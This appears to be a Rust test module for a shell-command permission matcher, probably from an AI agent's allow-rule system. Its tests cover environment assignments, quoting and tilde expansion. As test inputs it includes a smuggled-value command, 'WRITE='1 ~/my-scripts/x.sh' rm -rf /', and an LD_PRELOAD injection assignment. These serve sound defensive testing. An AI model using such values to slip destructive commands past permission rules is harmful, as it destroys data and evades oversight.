        assert!(m.matches_cmd(&cmd("WRITE=1 ~/my-scripts/x.sh --force")));
        assert!(m.matches_cmd(&cmd("~/my-scripts/x.sh")));
        // ...but only THAT assignment; a different one is a different command.
        assert!(!m.matches_cmd(&cmd("WRITE=0 ~/my-scripts/x.sh")));
        assert!(!m.matches_cmd(&cmd("DEBUG=1 ~/my-scripts/x.sh")));
    }

    #[test]
    fn every_assignment_must_be_accounted_for() {
        let m = matcher(&["A=1 tool:*"]);
        assert!(m.matches_cmd(&cmd("A=1 tool")));
        // A second assignment the rule never mentioned makes it a different command.
        assert!(!m.matches_cmd(&cmd("A=1 B=2 tool")));
        assert!(!m.matches_cmd(&cmd("B=2 A=1 tool")));
    }

    #[test]
    fn an_exact_rule_behaves_the_same_as_a_glob_rule() {
        let exact = matcher(&["tool run"]);
        assert!(exact.matches_cmd(&cmd("tool run")));
        assert!(!exact.matches_cmd(&cmd("WRITE=1 tool run")));
    }

    /// An env VALUE containing whitespace has no unambiguous flat rendering, and assignments sit
    /// BEFORE the program name — so a value that swallows the rest of a pattern would let a rule
    /// for one program match a different one. This was live for a few minutes during development:
    /// `Bash(WRITE=1 ~/my-scripts/x.sh:*)` matched `WRITE='1 ~/my-scripts/x.sh' rm -rf /`,
    /// which runs `rm`. Such a command now matches nothing.
    #[test]
    fn a_value_containing_whitespace_matches_no_rule() {
        let m = matcher(&["WRITE=1 ~/my-scripts/x.sh:*"]);
        assert!(m.matches_cmd(&cmd("WRITE=1 ~/my-scripts/x.sh --force")));
        assert!(
            !m.matches_cmd(&cmd("WRITE='1 ~/my-scripts/x.sh' rm -rf /")),
            "a spaced value smuggled the pattern and matched a different program",
        );

        // Same shape without the glob: two different programs must not share a rendering.
        let n = matcher(&["FOO=bar baz ls"]);
        assert!(n.matches_cmd(&cmd("FOO=bar baz ls"))); // runs `baz`
        assert!(!n.matches_cmd(&cmd("FOO='bar baz' ls"))); // runs `ls`
    }

    /// Quoted WORDS keep matching — `git commit -m 'a message'` is ordinary, and a quoted argument
    /// cannot change which program runs, since the program is the first word either way. Only the
    /// pre-program assignments are refused.
    #[test]
    fn a_quoted_word_still_matches() {
        let m = matcher(&["git commit -m:*"]);
        assert!(m.matches_cmd(&cmd("git commit -m 'a message with spaces'")));
    }

    /// The property, over every rule shape the matcher supports: if a command matches a rule, then
    /// the same command with ANY assignment prepended must not — unless the rule declares it.
    /// Stated generally so a future pattern form cannot reintroduce the hole for one spelling.
    #[test]
    fn prepending_any_assignment_breaks_a_match_the_rule_does_not_declare() {
        let rules = ["tool", "tool:*", "tool sub", "tool sub:*", "~/my-scripts/x.sh:*"];
        let commands = ["tool", "tool sub", "tool sub --flag", "~/my-scripts/x.sh --flag"];
        let assignments = ["WRITE=1", "PROJECT=p", "LD_PRELOAD=/tmp/e.so", "A=1"];

        let mut checked = 0;
        for rule in rules {
            let m = matcher(&[rule]);
            for c in commands {
                if !m.matches_cmd(&cmd(c)) {
                    continue; // only meaningful where the bare command DOES match
                }
                for a in assignments {
                    let prefixed = format!("{a} {c}");
                    assert!(!m.matches_cmd(&cmd(&prefixed)), "rule `{rule}` matched `{prefixed}` without declaring `{a}`",);
                    checked += 1;
                }
            }
        }
        assert!(checked > 0, "no rule/command pair matched — the property would be vacuous");
    }

    proptest::proptest! {
        /// An empty or root HOME means there is no home to canonicalize to. Expanding `~/x`
        /// against one produced `/x`, a different file, so a grant for either would cover both.
        #[test]
        fn without_a_usable_home_every_word_is_left_alone(
            text in "[~]/[a-z]{0,8}( [~]?/?[a-z.]{0,10}){0,4}",
            home in proptest::prop_oneof![proptest::strategy::Just(""), proptest::strategy::Just("/")],
        ) {
            proptest::prop_assert_eq!(canonicalize_home(&text, home), text);
        }

        /// A bare `~` and a leading `~/` both name the home directory, with or without a trailing
        /// slash on HOME, so a grant spelled absolutely covers either.
        #[test]
        fn a_usable_home_expands_both_tilde_spellings(
            home in "/[a-z]{1,8}(/[a-z]{1,8}){0,2}",
            slash in proptest::bool::ANY,
            rest in "[a-z.]{1,10}",
        ) {
            let given = if slash { format!("{home}/") } else { home.clone() };
            let text = format!("ls ~ ~/{rest}");
            proptest::prop_assert_eq!(canonicalize_home(&text, &given), format!("ls {home} {home}/{rest}"));
        }
    }

    #[test]
    fn with_loaded_if_unset_preserves_an_active_scope() {
        let _outer = in_force(&Matcher::from_allow_patterns(&["zz"]));
        assert!(with_loaded_if_unset().is_none());
    }
}

#[cfg(test)]
mod rule_scope_tests;
